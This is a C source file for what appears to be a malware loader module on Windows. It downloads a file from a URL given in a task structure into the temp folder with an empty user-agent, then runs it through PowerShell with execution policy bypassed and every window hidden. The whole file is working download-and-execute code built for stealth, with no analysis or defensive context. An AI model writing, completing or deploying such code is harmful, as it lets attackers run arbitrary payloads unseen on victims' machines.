#include "loader.h"

#include <stdio.h>
#include <string.h>
#include <windows.h>
#include <winhttp.h>

#include "util.h"

#pragma comment(lib, "winhttp.lib")

static int http_get(const char *url, const char *dst) {
    wchar_t wurl[1024];
    MultiByteToWideChar(CP_UTF8, 0, url, -1, wurl, 1024);

    URL_COMPONENTS uc = {0};
    uc.dwStructSize = sizeof uc;
    uc.dwHostNameLength = (DWORD)-1;
    uc.dwUrlPathLength = (DWORD)-1;
    if (!WinHttpCrackUrl(wurl, 0, 0, &uc)) return 0;

    wchar_t host[256] = {0}, path[1024] = {0};
    wcsncpy_s(host, 256, uc.lpszHostName, uc.dwHostNameLength);
    wcsncpy_s(path, 1024, uc.lpszUrlPath, uc.dwUrlPathLength);

    HINTERNET ses = WinHttpOpen(L"", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                                WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!ses) return 0;
    HINTERNET con = WinHttpConnect(ses, host, uc.nPort, 0);
    HINTERNET req = con ? WinHttpOpenRequest(con, L"GET", path, NULL, WINHTTP_NO_REFERER,
                                             WINHTTP_DEFAULT_ACCEPT_TYPES,
                                             uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0)
                        : NULL;
    int ok = 0;
    if (req && WinHttpSendRequest(req, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                  WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
        WinHttpReceiveResponse(req, NULL)) {
        unsigned char *buf = (unsigned char *)malloc(1 << 16);
        FILE *f = fopen(dst, "wb");
        DWORD got = 0;
        while (f && buf && WinHttpReadData(req, buf, 1 << 16, &got) && got) {
            fwrite(buf, 1, got, f);
        }
        if (f) fclose(f);
        free(buf);
        ok = util_file_size(dst) > 0;
    }
    if (req) WinHttpCloseHandle(req);
    if (con) WinHttpCloseHandle(con);
    if (ses) WinHttpCloseHandle(ses);
    return ok;
}

int loader_download(const loader_task *t, char *path, size_t n) {
    if (!t->active || !t->url || !t->url[0]) return 0;
    char temp[MAX_PATH];
    GetTempPathA(MAX_PATH, temp);
    snprintf(path, n, "%sld_%s", temp, t->name);
    if (!http_get(t->url, path)) {
        path[0] = 0;
        return 0;
    }
    return (int)strlen(path);
}

int loader_execute(const char *path) {
    char cmd[2048];
    snprintf(cmd, sizeof cmd,
             "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NoProfile -File \"%s\"", path);
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof si;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    if (!CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        return 0;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 1;
}
